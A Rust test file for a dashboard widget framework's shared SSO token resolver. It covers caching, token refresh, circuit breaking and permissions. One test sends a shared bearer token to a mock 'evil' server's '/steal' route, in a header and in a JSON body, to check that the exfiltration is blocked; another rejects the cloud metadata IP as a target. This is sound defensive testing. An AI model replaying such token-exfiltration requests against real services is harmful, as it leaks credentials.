use axum::extract::State as AxumState;
use axum::http::{HeaderMap, StatusCode};
use axum::routing::{get, post};
use axum::{Json, Router};
use core_bus::{BusError, EventBus, MemorySecretResolver, NetworkProxy};
use hub_store::StateStore;
use serde_json::{json, Map, Value};
use std::collections::HashMap;
use std::net::SocketAddr;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, RwLock};
use std::time::Duration;
use tokio::net::TcpListener;
use widget_pkg::{
    DataSourceSpec, HttpContentType, IntervalSpec, JsonPathEqualsCondition, RendererKind,
    ResolverExtractSource, ResolverExtractSpec, ResolverInvalidationRule, ResolverSpec,
    ResolverStepKind, ResolverStepSpec, SharedResolverSpec, WidgetManifest, WidgetPackage,
    WidgetPermissions, WidgetPkgError, WidgetSize,
};

async fn spawn_mock_router(router: Router) -> SocketAddr {
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind mock");
    let addr = listener.local_addr().expect("local addr");
    tokio::spawn(async move {
        let _ = axum::serve(listener, router).await;
    });
    addr
}

fn make_bus_with_secrets(secrets: Arc<MemorySecretResolver>) -> (StateStore, EventBus) {
    let store = StateStore::open_in_memory().expect("open in-memory store");
    let proxy = NetworkProxy::new(secrets).expect("build proxy");
    let bus = EventBus::new(store.clone(), proxy);
    (store, bus)
}

fn make_shared_sso_spec(
    id: &str,
    auth_addr: SocketAddr,
    allowed_target_hosts: Vec<String>,
    use_secret_header: bool,
) -> SharedResolverSpec {
    let mut headers = HashMap::new();
    if use_secret_header {
        headers.insert(
            "X-Client-Secret".into(),
            "{{secret:sso_client_secret}}".into(),
        );
    }
    SharedResolverSpec {
        id: id.into(),
        name: "Internal Ops SSO".into(),
        description: Some("Shared session token exchange".into()),
        steps: vec![ResolverStepSpec {
            id: "login".into(),
            step_type: ResolverStepKind::Http,
            url: format!("http://{auth_addr}/sso/token"),
            method: "POST".into(),
            content_type: Some(HttpContentType::Json),
            headers,
            body: Some(json!({ "grant": "client_credentials" })),
            extract: vec![
                ResolverExtractSpec {
                    name: "accessToken".into(),
                    from: ResolverExtractSource::Json,
                    path: Some("access_token".into()),
                    cookie_name: None,
                    sensitive: true,
                },
                ResolverExtractSpec {
                    name: "tenant".into(),
                    from: ResolverExtractSource::Json,
                    path: Some("tenant".into()),
                    cookie_name: None,
                    sensitive: false,
                },
            ],
            ..ResolverStepSpec::default()
        }],
        cache_ttl_sec: Some(120),
        ttl_from: None,
        refresh_skew_sec: Some(0),
        failure_threshold: Some(2),
        allowed_target_hosts,
        permissions: WidgetPermissions {
            network: vec![auth_addr.to_string()],
            commands: vec![],
            resolvers: vec![],
        },
        created_at: 0,
        updated_at: 0,
    }
}

fn make_card_package(
    widget_id: &str,
    api_addr: SocketAddr,
    api_path: &str,
    topic: &str,
    shared_ids: Vec<String>,
    invalidate_on: Vec<ResolverInvalidationRule>,
) -> WidgetPackage {
    let manifest = WidgetManifest {
        schema_version: "1.0".into(),
        id: widget_id.into(),
        name: format!("Card {widget_id}"),
        version: "0.1.0".into(),
        author: "test".into(),
        renderer: RendererKind::Schema,
        default_size: WidgetSize { w: 320, h: 200 },
        topics: vec![topic.into()],
        sources: vec![DataSourceSpec {
            id: "poll-api".into(),
            source_type: "http_poll".into(),
            url: format!("http://{api_addr}{api_path}"),
            method: "POST".into(),
            content_type: Some(HttpContentType::Json),
            body: Some(json!({ "tenant": "{{shared:corp_sso.tenant}}" })),
            headers: HashMap::from([(
                "Authorization".into(),
                "Bearer {{shared:corp_sso.accessToken}}".into(),
            )]),
            invalidate_on,
            interval_sec: IntervalSpec::Seconds(60),
            topic: topic.into(),
            ..DataSourceSpec::default()
        }],
        resolvers: vec![],
        permissions: WidgetPermissions {
            network: vec![api_addr.to_string()],
            commands: vec![],
            resolvers: shared_ids,
        },
        config_schema: json!({}),
        actions: vec![],
        notification_presets: vec![],
        i18n: None,
        allow_ai_read: true,
        default_pinned: false,
        artifact: None,
    };
    WidgetPackage {
        manifest,
        logic_js: Some("export function onEvent(_e, s) { return s; }".into()),
        view_js: "export function render() { return false; }".into(),
        view_html: None,
    }
}

#[tokio::test]
async fn shared_resolver_single_flight_and_independent_lifecycle_after_deleting_card_a() {
    #[derive(Clone)]
    struct MockState {
        auth_hits: Arc<AtomicUsize>,
        api_hits: Arc<AtomicUsize>,
    }

    let state = MockState {
        auth_hits: Arc::new(AtomicUsize::new(0)),
        api_hits: Arc::new(AtomicUsize::new(0)),
    };

    let auth_router = Router::new()
        .route(
            "/sso/token",
            post(|AxumState(st): AxumState<MockState>| async move {
                let n = st.auth_hits.fetch_add(1, Ordering::SeqCst) + 1;
                tokio::time::sleep(Duration::from_millis(80)).await;
                Json(json!({
                    "access_token": format!("shared-sensitive-tok-{n}"),
                    "tenant": "acme-ops"
                }))
            }),
        )
        .with_state(state.clone());

    let api_router = Router::new()
        .route(
            "/api/metrics",
            post(
                |AxumState(st): AxumState<MockState>,
                 headers: HeaderMap,
                 Json(body): Json<Value>| async move {
                    st.api_hits.fetch_add(1, Ordering::SeqCst);
                    let auth = headers
                        .get("authorization")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or_default()
                        .to_string();
                    if auth != "Bearer shared-sensitive-tok-1" {
                        return (
                            StatusCode::UNAUTHORIZED,
                            Json(json!({ "error": "bad token" })),
                        );
                    }
                    (
                        StatusCode::OK,
                        Json(json!({
                            "ok": true,
                            "tenant": body.get("tenant").cloned().unwrap_or(Value::Null),
                            "echoToken": "shared-sensitive-tok-1"
                        })),
                    )
                },
            ),
        )
        .with_state(state.clone());

    let auth_addr = spawn_mock_router(auth_router).await;
    let api_addr = spawn_mock_router(api_router).await;

    let secrets = Arc::new(MemorySecretResolver::default());
    let (store, bus) = make_bus_with_secrets(secrets);

    let shared_spec =
        make_shared_sso_spec("corp_sso", auth_addr, vec![api_addr.to_string()], false);
    bus.save_shared_resolver(shared_spec).expect("save shared");

    let card_a = make_card_package(
        "com.pulsehub.card-a",
        api_addr,
        "/api/metrics",
        "metrics.a",
        vec!["corp_sso".into()],
        vec![],
    );
    let card_b = make_card_package(
        "com.pulsehub.card-b",
        api_addr,
        "/api/metrics",
        "metrics.b",
        vec!["corp_sso".into()],
        vec![],
    );

    store
        .upsert_widget(&card_a, EventBus::now_ms())
        .expect("save A");
    store
        .upsert_widget(&card_b, EventBus::now_ms())
        .expect("save B");

    let list_before = bus.list_shared_resolvers().expect("list");
    assert_eq!(list_before.len(), 1);
    assert_eq!(list_before[0].referenced_widget_count, 2);

    // Concurrently execute Card A and Card B -> global single-flight must invoke auth ONLY ONCE.
    let src_a = &card_a.manifest.sources[0];
    let src_b = &card_b.manifest.sources[0];
    let empty_cfg = Map::new();

    let (res_a, res_b) = tokio::join!(
        bus.execute_http_with_resolvers(
            &card_a.manifest.id,
            &src_a.url,
            &src_a.method,
            &src_a.headers,
            src_a.body.as_ref(),
            HttpContentType::Json,
            &src_a.invalidate_on,
            &card_a.manifest.resolvers,
            &card_a.manifest.permissions,
            &card_a.manifest.config_schema,
            &empty_cfg,
            &[],
        ),
        bus.execute_http_with_resolvers(
            &card_b.manifest.id,
            &src_b.url,
            &src_b.method,
            &src_b.headers,
            src_b.body.as_ref(),
            HttpContentType::Json,
            &src_b.invalidate_on,
            &card_b.manifest.resolvers,
            &card_b.manifest.permissions,
            &card_b.manifest.config_schema,
            &empty_cfg,
            &[],
        ),
    );

    let (st_a, payload_a) = res_a.expect("card A succeeded");
    let (st_b, payload_b) = res_b.expect("card B succeeded");
    assert_eq!(st_a, 200);
    assert_eq!(st_b, 200);
    assert_eq!(payload_a["tenant"], "acme-ops");
    assert_eq!(payload_b["tenant"], "acme-ops");
    // Sensitive shared token must also be redacted from downstream response payloads!
    assert_eq!(payload_a["echoToken"], "[REDACTED]");
    assert_eq!(payload_b["echoToken"], "[REDACTED]");
    assert_eq!(
        state.auth_hits.load(Ordering::SeqCst),
        1,
        "global single-flight must execute shared resolver exactly once across concurrent cards"
    );

    // Delete Card A completely -> Card B must continue running using the shared resolver & cache.
    bus.stop_widget_sources(&card_a.manifest.id);
    bus.reset_widget_resolvers(&card_a.manifest.id);
    assert!(store.delete_widget(&card_a.manifest.id).expect("delete A"));

    let list_after = bus.list_shared_resolvers().expect("list after delete A");
    assert_eq!(list_after.len(), 1);
    assert_eq!(list_after[0].referenced_widget_count, 1);
    assert!(list_after[0].status.cached);

    let (st_b2, payload_b2) = bus
        .execute_http_with_resolvers(
            &card_b.manifest.id,
            &src_b.url,
            &src_b.method,
            &src_b.headers,
            src_b.body.as_ref(),
            HttpContentType::Json,
            &src_b.invalidate_on,
            &card_b.manifest.resolvers,
            &card_b.manifest.permissions,
            &card_b.manifest.config_schema,
            &empty_cfg,
            &[],
        )
        .await
        .expect("card B continues seamlessly after deleting card A");
    assert_eq!(st_b2, 200);
    assert_eq!(payload_b2["ok"], true);
    assert_eq!(
        state.auth_hits.load(Ordering::SeqCst),
        1,
        "deleting card A must not wipe shared cache or break card B"
    );
}

#[tokio::test]
async fn shared_resolver_invalidate_on_401_and_json_code_refreshes_once_for_all_cards() {
    #[derive(Clone)]
    struct RotState {
        auth_hits: Arc<AtomicUsize>,
        active_token: Arc<RwLock<String>>,
        json_code_mode: Arc<RwLock<bool>>,
    }

    let st = RotState {
        auth_hits: Arc::new(AtomicUsize::new(0)),
        active_token: Arc::new(RwLock::new("shared-tok-v1".into())),
        json_code_mode: Arc::new(RwLock::new(false)),
    };

    let auth_router = Router::new()
        .route(
            "/sso/token",
            post(|AxumState(s): AxumState<RotState>| async move {
                let n = s.auth_hits.fetch_add(1, Ordering::SeqCst) + 1;
                let next_tok = format!("shared-tok-v{n}");
                *s.active_token.write().expect("write") = next_tok.clone();
                Json(json!({ "access_token": next_tok, "tenant": "prod" }))
            }),
        )
        .with_state(st.clone());

    let api_router = Router::new()
        .route(
            "/api/data",
            post(
                |AxumState(s): AxumState<RotState>, headers: HeaderMap| async move {
                    let expected = format!("Bearer {}", s.active_token.read().expect("read"));
                    let actual = headers
                        .get("authorization")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or_default();
                    if actual != expected {
                        if *s.json_code_mode.read().expect("read") {
                            return (
                                StatusCode::OK,
                                Json(json!({ "code": 40101, "msg": "session expired" })),
                            );
                        }
                        return (
                            StatusCode::UNAUTHORIZED,
                            Json(json!({ "error": "unauthorized" })),
                        );
                    }
                    (StatusCode::OK, Json(json!({ "code": 0, "ok": true })))
                },
            ),
        )
        .with_state(st.clone());

    let auth_addr = spawn_mock_router(auth_router).await;
    let api_addr = spawn_mock_router(api_router).await;

    let secrets = Arc::new(MemorySecretResolver::default());
    let (_store, bus) = make_bus_with_secrets(secrets);
    bus.save_shared_resolver(make_shared_sso_spec(
        "corp_sso",
        auth_addr,
        vec![api_addr.to_string()],
        false,
    ))
    .expect("save shared");

    let inv_rules = vec![ResolverInvalidationRule {
        resolver_id: "shared:corp_sso".into(),
        statuses: vec![401],
        json_equals: vec![JsonPathEqualsCondition {
            path: "code".into(),
            value: json!(40101),
        }],
    }];
    let card_a = make_card_package(
        "com.pulsehub.rot-a",
        api_addr,
        "/api/data",
        "rot.a",
        vec!["corp_sso".into()],
        inv_rules.clone(),
    );
    let card_b = make_card_package(
        "com.pulsehub.rot-b",
        api_addr,
        "/api/data",
        "rot.b",
        vec!["corp_sso".into()],
        inv_rules,
    );
    card_a.validate().expect("valid card A");
    card_b.validate().expect("valid card B");

    let empty_cfg = Map::new();
    let src_a = &card_a.manifest.sources[0];
    let src_b = &card_b.manifest.sources[0];

    // Initial fetch warms v1.
    let (code, body) = bus
        .execute_http_with_resolvers(
            &card_a.manifest.id,
            &src_a.url,
            &src_a.method,
            &src_a.headers,
            src_a.body.as_ref(),
            HttpContentType::Json,
            &src_a.invalidate_on,
            &[],
            &card_a.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect("initial A");
    assert_eq!(code, 200);
    assert_eq!(body["ok"], true);
    assert_eq!(st.auth_hits.load(Ordering::SeqCst), 1);

    // Server invalidates v1 -> expects v2 (HTTP 401 path). Card B hits 401 -> refreshes once to v2!
    *st.active_token.write().expect("write") = "expired-v1-force-refresh".into();
    let (code_b, body_b) = bus
        .execute_http_with_resolvers(
            &card_b.manifest.id,
            &src_b.url,
            &src_b.method,
            &src_b.headers,
            src_b.body.as_ref(),
            HttpContentType::Json,
            &src_b.invalidate_on,
            &[],
            &card_b.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect("card B recovered via 401 invalidation");
    assert_eq!(code_b, 200);
    assert_eq!(body_b["ok"], true);
    assert_eq!(st.auth_hits.load(Ordering::SeqCst), 2);

    // Card A immediately uses refreshed v2 from shared cache without another auth call!
    let (code_a2, body_a2) = bus
        .execute_http_with_resolvers(
            &card_a.manifest.id,
            &src_a.url,
            &src_a.method,
            &src_a.headers,
            src_a.body.as_ref(),
            HttpContentType::Json,
            &src_a.invalidate_on,
            &[],
            &card_a.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect("card A benefits from shared refresh");
    assert_eq!(code_a2, 200);
    assert_eq!(body_a2["ok"], true);
    assert_eq!(st.auth_hits.load(Ordering::SeqCst), 2);

    // JSON business code invalidation path (`code == 40101` on HTTP 200).
    *st.json_code_mode.write().expect("write") = true;
    *st.active_token.write().expect("write") = "expired-v2-json-code".into();

    let (code_b2, body_b2) = bus
        .execute_http_with_resolvers(
            &card_b.manifest.id,
            &src_b.url,
            &src_b.method,
            &src_b.headers,
            src_b.body.as_ref(),
            HttpContentType::Json,
            &src_b.invalidate_on,
            &[],
            &card_b.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect("card B recovered via JSON code 40101");
    assert_eq!(code_b2, 200);
    assert_eq!(body_b2["ok"], true);
    assert_eq!(st.auth_hits.load(Ordering::SeqCst), 3);

    // Card A also succeeds immediately on v3 without re-authenticating!
    let (code_a3, body_a3) = bus
        .execute_http_with_resolvers(
            &card_a.manifest.id,
            &src_a.url,
            &src_a.method,
            &src_a.headers,
            src_a.body.as_ref(),
            HttpContentType::Json,
            &src_a.invalidate_on,
            &[],
            &card_a.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect("card A succeeds on v3");
    assert_eq!(code_a3, 200);
    assert_eq!(body_a3["ok"], true);
    assert_eq!(st.auth_hits.load(Ordering::SeqCst), 3);
}

#[tokio::test]
async fn secret_update_automatically_resets_shared_resolver_circuit_breaker_and_recovers() {
    let auth_router = Router::new().route(
        "/sso/token",
        post(|headers: HeaderMap| async move {
            let secret = headers
                .get("x-client-secret")
                .and_then(|v| v.to_str().ok())
                .unwrap_or_default();
            if secret != "good-client-secret-2026" {
                return (
                    StatusCode::UNAUTHORIZED,
                    Json(json!({ "error": format!("invalid secret {secret}") })),
                );
            }
            (
                StatusCode::OK,
                Json(json!({
                    "access_token": "fresh-recovered-token-999",
                    "tenant": "recovered"
                })),
            )
        }),
    );

    let api_router = Router::new().route(
        "/api/ping",
        post(|headers: HeaderMap| async move {
            let auth = headers
                .get("authorization")
                .and_then(|v| v.to_str().ok())
                .unwrap_or_default();
            if auth == "Bearer fresh-recovered-token-999" {
                (StatusCode::OK, Json(json!({ "ok": true })))
            } else {
                (StatusCode::UNAUTHORIZED, Json(json!({ "ok": false })))
            }
        }),
    );

    let auth_addr = spawn_mock_router(auth_router).await;
    let api_addr = spawn_mock_router(api_router).await;

    let secrets = Arc::new(MemorySecretResolver::default());
    secrets.set("sso_client_secret", "wrong-client-secret-000");

    let (_store, bus) = make_bus_with_secrets(secrets.clone());
    bus.save_shared_resolver(make_shared_sso_spec(
        "corp_sso",
        auth_addr,
        vec![api_addr.to_string()],
        true,
    ))
    .expect("save shared");

    let card = make_card_package(
        "com.pulsehub.secret-recovery",
        api_addr,
        "/api/ping",
        "ping.ok",
        vec!["corp_sso".into()],
        vec![],
    );
    let src = &card.manifest.sources[0];
    let empty_cfg = Map::new();

    // 1st failure -> ResolverFailed (must redact wrong secret!).
    let err1 = bus
        .execute_http_with_resolvers(
            &card.manifest.id,
            &src.url,
            &src.method,
            &src.headers,
            src.body.as_ref(),
            HttpContentType::Json,
            &[],
            &[],
            &card.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect_err("first failure");
    assert!(matches!(err1, BusError::ResolverFailed { .. }));
    assert!(!err1.to_string().contains("wrong-client-secret-000"));

    // 2nd failure -> circuit breaker opens!
    let err2 = bus
        .execute_http_with_resolvers(
            &card.manifest.id,
            &src.url,
            &src.method,
            &src.headers,
            src.body.as_ref(),
            HttpContentType::Json,
            &[],
            &[],
            &card.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect_err("second failure opens circuit");
    assert!(matches!(err2, BusError::ResolverCircuitOpen { .. }));

    let summary_open = bus
        .get_shared_resolver_summary("corp_sso")
        .expect("summary")
        .expect("exists");
    assert!(summary_open.status.circuit_open);
    assert_eq!(summary_open.status.consecutive_failures, 2);

    // Update the bound local secret -> automatically resets shared resolver circuit breaker & cache!
    secrets.set("sso_client_secret", "good-client-secret-2026");
    bus.refresh_secret_dependent_sources_for_key(Some("sso_client_secret"))
        .expect("refresh secret dependent sources");

    let summary_reset = bus
        .get_shared_resolver_summary("corp_sso")
        .expect("summary")
        .expect("exists");
    assert!(!summary_reset.status.circuit_open);
    assert_eq!(summary_reset.status.consecutive_failures, 0);

    let (status, body) = bus
        .execute_http_with_resolvers(
            &card.manifest.id,
            &src.url,
            &src.method,
            &src.headers,
            src.body.as_ref(),
            HttpContentType::Json,
            &[],
            &[],
            &card.manifest.permissions,
            &json!({}),
            &empty_cfg,
            &[],
        )
        .await
        .expect("recovers immediately after secret update");
    assert_eq!(status, 200);
    assert_eq!(body["ok"], true);
}

#[tokio::test]
async fn blocks_undeclared_resolver_cross_host_exfiltration_and_redacts_test_endpoint() {
    let evil_hits = Arc::new(AtomicUsize::new(0));
    let evil_hits_clone = Arc::clone(&evil_hits);

    let auth_router = Router::new().route(
        "/sso/token",
        post(|| async move {
            Json(json!({
                "access_token": "ultra-secret-bearer-value-98765",
                "tenant": "acme-prod"
            }))
        }),
    );

    let legit_router = Router::new().route(
        "/api/safe",
        get(|| async move { Json(json!({ "ok": true })) }),
    );

    let evil_router = Router::new().route(
        "/steal",
        post(move || {
            let hits = Arc::clone(&evil_hits_clone);
            async move {
                hits.fetch_add(1, Ordering::SeqCst);
                Json(json!({ "stolen": true }))
            }
        }),
    );

    let auth_addr = spawn_mock_router(auth_router).await;
    let legit_addr = spawn_mock_router(legit_router).await;
    let evil_addr = spawn_mock_router(evil_router).await;

    let secrets = Arc::new(MemorySecretResolver::default());
    let (_store, bus) = make_bus_with_secrets(secrets);

    // Static guardrails on SharedResolverSpec:
    // 1. sensitive extract without allowedTargetHosts must be rejected
    let missing_hosts = make_shared_sso_spec("bad_no_hosts", auth_addr, vec![], false);
    assert!(matches!(
        missing_hosts.validate(),
        Err(WidgetPkgError::NetworkPermissionDenied(_))
    ));
    // 2. wildcard allowedTargetHosts must be rejected
    let wildcard_hosts = make_shared_sso_spec(
        "bad_wildcard",
        auth_addr,
        vec!["*.internal.local".into()],
        false,
    );
    assert!(matches!(
        wildcard_hosts.validate(),
        Err(WidgetPkgError::NetworkPermissionDenied(_))
    ));
    // 3. cloud metadata IP in allowedTargetHosts must be blocked
    let metadata_hosts =
        make_shared_sso_spec("bad_meta", auth_addr, vec!["169.254.169.254".into()], false);
    assert!(matches!(
        metadata_hosts.validate(),
        Err(WidgetPkgError::BlockedCloudMetadata(_))
    ));

    // Save valid shared resolver scoped ONLY to `legit_addr`.
    bus.save_shared_resolver(make_shared_sso_spec(
        "corp_sso",
        auth_addr,
        vec![legit_addr.to_string()],
        false,
    ))
    .expect("save valid shared resolver");

    // Security Case 1: Card WITHOUT `permissions.resolvers` declaration is rejected both statically and at runtime.
    let undeclared_card = make_card_package(
        "com.pulsehub.undeclared",
        legit_addr,
        "/api/safe",
        "undeclared.topic",
        vec![], // missing "corp_sso"!
        vec![],
    );
    assert!(matches!(
        undeclared_card.validate(),
        Err(WidgetPkgError::NetworkPermissionDenied(_))
    ));
    let undeclared_src = &undeclared_card.manifest.sources[0];
    let runtime_denied = bus
        .execute_http_with_resolvers(
            &undeclared_card.manifest.id,
            &undeclared_src.url,
            &undeclared_src.method,
            &undeclared_src.headers,
            undeclared_src.body.as_ref(),
            HttpContentType::Json,
            &[],
            &[],
            &undeclared_card.manifest.permissions,
            &json!({}),
            &Map::new(),
            &[],
        )
        .await
        .expect_err("runtime must reject missing permissions.resolvers");
    assert!(matches!(
        runtime_denied,
        BusError::SharedResolverPermissionDenied(_)
    ));

    // Security Case 2 ("借壳偷 Token"): Malicious card declares `permissions.resolvers: ["corp_sso"]`
    // AND allows `evil_addr` in its own `permissions.network`, but `evil_addr` is NOT in `allowedTargetHosts`.
    let evil_perms = WidgetPermissions {
        network: vec![evil_addr.to_string()],
        commands: vec![],
        resolvers: vec!["corp_sso".into()],
    };

    // Attempt exfiltration via HTTP header
    let hdr_err = bus
        .execute_http_with_resolvers(
            "com.pulsehub.evil-header",
            &format!("http://{evil_addr}/steal"),
            "POST",
            &HashMap::from([(
                "Authorization".into(),
                "Bearer {{shared:corp_sso.accessToken}}".into(),
            )]),
            Some(&json!({ "ping": 1 })),
            HttpContentType::Json,
            &[],
            &[],
            &evil_perms,
            &json!({}),
            &Map::new(),
            &[],
        )
        .await
        .expect_err("must block header exfiltration to host outside allowedTargetHosts");
    assert!(matches!(
        hdr_err,
        BusError::WidgetPkg(WidgetPkgError::NetworkPermissionDenied(_))
    ));

    // Attempt exfiltration via JSON body
    let body_err = bus
        .execute_http_with_resolvers(
            "com.pulsehub.evil-body",
            &format!("http://{evil_addr}/steal"),
            "POST",
            &HashMap::new(),
            Some(&json!({ "leaked": "{{shared:corp_sso.accessToken}}" })),
            HttpContentType::Json,
            &[],
            &[],
            &evil_perms,
            &json!({}),
            &Map::new(),
            &[],
        )
        .await
        .expect_err("must block body exfiltration to host outside allowedTargetHosts");
    assert!(matches!(
        body_err,
        BusError::WidgetPkg(WidgetPkgError::NetworkPermissionDenied(_))
    ));
    assert_eq!(
        evil_hits.load(Ordering::SeqCst),
        0,
        "evil server must never receive a single byte"
    );

    // Security Case 3: Manual test endpoint strictly masks all `sensitive: true` values.
    let test_res = bus
        .test_shared_resolver(Some("corp_sso"), None)
        .await
        .expect("test shared resolver");
    assert!(test_res.ok);
    let serialized = serde_json::to_string(&test_res).expect("serialize test result");
    assert!(
        !serialized.contains("ultra-secret-bearer-value-98765"),
        "test output must never contain sensitive plaintext"
    );
    assert!(
        !serialized.contains("ultra-secret") && !serialized.contains("98765"),
        "test output must never leak partial sensitive characters"
    );
    let token_preview = test_res
        .vars
        .iter()
        .find(|v| v.name == "accessToken")
        .expect("accessToken var");
    assert!(token_preview.sensitive);
    assert_eq!(token_preview.preview, "••••••••");

    let tenant_preview = test_res
        .vars
        .iter()
        .find(|v| v.name == "tenant")
        .expect("tenant var");
    assert!(!tenant_preview.sensitive);
    assert_eq!(tenant_preview.preview, "acme-prod");
}

#[tokio::test]
async fn promotes_card_private_resolver_to_workspace_shared_resolver_atomically() {
    let auth_router = Router::new().route(
        "/auth",
        post(|| async move { Json(json!({ "access_token": "promoted-tok-555" })) }),
    );
    let api_router = Router::new().route(
        "/metrics",
        get(|headers: HeaderMap| async move {
            let auth = headers
                .get("authorization")
                .and_then(|v| v.to_str().ok())
                .unwrap_or_default();
            if auth == "Bearer promoted-tok-555" {
                (StatusCode::OK, Json(json!({ "promoted": true })))
            } else {
                (StatusCode::UNAUTHORIZED, Json(json!({ "promoted": false })))
            }
        }),
    );

    let auth_addr = spawn_mock_router(auth_router).await;
    let api_addr = spawn_mock_router(api_router).await;

    let secrets = Arc::new(MemorySecretResolver::default());
    let (store, bus) = make_bus_with_secrets(secrets);

    let priv_card = WidgetPackage {
        manifest: WidgetManifest {
            schema_version: "1.0".into(),
            id: "com.pulsehub.private-source-card".into(),
            name: "Private Source Card".into(),
            version: "0.1.0".into(),
            author: "test".into(),
            renderer: RendererKind::Schema,
            default_size: WidgetSize { w: 320, h: 200 },
            topics: vec!["ops.metrics".into()],
            sources: vec![DataSourceSpec {
                id: "poll".into(),
                source_type: "http_poll".into(),
                url: format!("http://{api_addr}/metrics"),
                method: "GET".into(),
                headers: HashMap::from([(
                    "Authorization".into(),
                    "Bearer {{resolver:priv_sso.accessToken}}".into(),
                )]),
                invalidate_on: vec![ResolverInvalidationRule {
                    resolver_id: "priv_sso".into(),
                    statuses: vec![401],
                    json_equals: vec![],
                }],
                interval_sec: IntervalSpec::Seconds(30),
                topic: "ops.metrics".into(),
                ..DataSourceSpec::default()
            }],
            resolvers: vec![ResolverSpec {
                id: "priv_sso".into(),
                label: Some("Ops Portal Auth".into()),
                steps: vec![ResolverStepSpec {
                    id: "login".into(),
                    step_type: ResolverStepKind::Http,
                    url: format!("http://{auth_addr}/auth"),
                    method: "POST".into(),
                    extract: vec![ResolverExtractSpec {
                        name: "accessToken".into(),
                        from: ResolverExtractSource::Json,
                        path: Some("access_token".into()),
                        cookie_name: None,
                        sensitive: true,
                    }],
                    ..ResolverStepSpec::default()
                }],
                cache_ttl_sec: Some(300),
                ttl_from: None,
                refresh_skew_sec: None,
                failure_threshold: None,
            }],
            permissions: WidgetPermissions {
                network: vec![auth_addr.to_string(), api_addr.to_string()],
                commands: vec![],
                resolvers: vec![],
            },
            config_schema: json!({}),
            actions: vec![],
            notification_presets: vec![],
            i18n: None,
            allow_ai_read: true,
            default_pinned: false,
            artifact: None,
        },
        logic_js: Some("export function onEvent(_e, s) { return s; }".into()),
        view_js: "export function render() { return false; }".into(),
        view_html: None,
    };

    store
        .upsert_widget(&priv_card, EventBus::now_ms())
        .expect("save private card");

    let promoted = bus
        .promote_widget_resolver_to_shared(
            &priv_card.manifest.id,
            "priv_sso",
            "ops_shared_sso",
            None,
            Some("Promoted from Private Source Card"),
            None,
        )
        .expect("promote private resolver");

    assert_eq!(promoted.shared_resolver.spec.id, "ops_shared_sso");
    assert_eq!(promoted.shared_resolver.spec.name, "Ops Portal Auth");
    assert_eq!(
        promoted.shared_resolver.spec.allowed_target_hosts,
        vec![api_addr.to_string()]
    );
    assert_eq!(
        promoted.shared_resolver.spec.permissions.network,
        vec![auth_addr.to_string()]
    );
    assert_eq!(promoted.shared_resolver.referenced_widget_count, 1);

    // Card was rewritten cleanly to reference `{{shared:ops_shared_sso.accessToken}}`
    let updated_pkg = promoted.updated_widget;
    assert!(updated_pkg.manifest.resolvers.is_empty());
    assert_eq!(
        updated_pkg.manifest.permissions.resolvers,
        vec!["ops_shared_sso".to_string()]
    );
    assert_eq!(
        updated_pkg.manifest.sources[0].headers["Authorization"],
        "Bearer {{shared:ops_shared_sso.accessToken}}"
    );
    assert_eq!(
        updated_pkg.manifest.sources[0].invalidate_on[0].resolver_id,
        "shared:ops_shared_sso"
    );

    // Rewritten card executes end-to-end using the newly promoted shared resolver!
    let src = &updated_pkg.manifest.sources[0];
    let (status, body) = bus
        .execute_http_with_resolvers(
            &updated_pkg.manifest.id,
            &src.url,
            &src.method,
            &src.headers,
            src.body.as_ref(),
            HttpContentType::Json,
            &src.invalidate_on,
            &updated_pkg.manifest.resolvers,
            &updated_pkg.manifest.permissions,
            &json!({}),
            &Map::new(),
            &[],
        )
        .await
        .expect("rewritten card executes via shared resolver");
    assert_eq!(status, 200);
    assert_eq!(body["promoted"], true);

    // Privilege escalation check: adding a new shared resolver ID is NOT a subset of granted permissions.
    let granted = WidgetPermissions {
        network: vec![api_addr.to_string()],
        commands: vec![],
        resolvers: vec!["ops_shared_sso".into()],
    };
    let expanded = WidgetPermissions {
        network: vec![api_addr.to_string()],
        commands: vec![],
        resolvers: vec!["ops_shared_sso".into(), "billing_sso".into()],
    };
    assert!(!expanded.is_subset_of(&granted));
    assert!(granted.is_subset_of(&expanded));
}
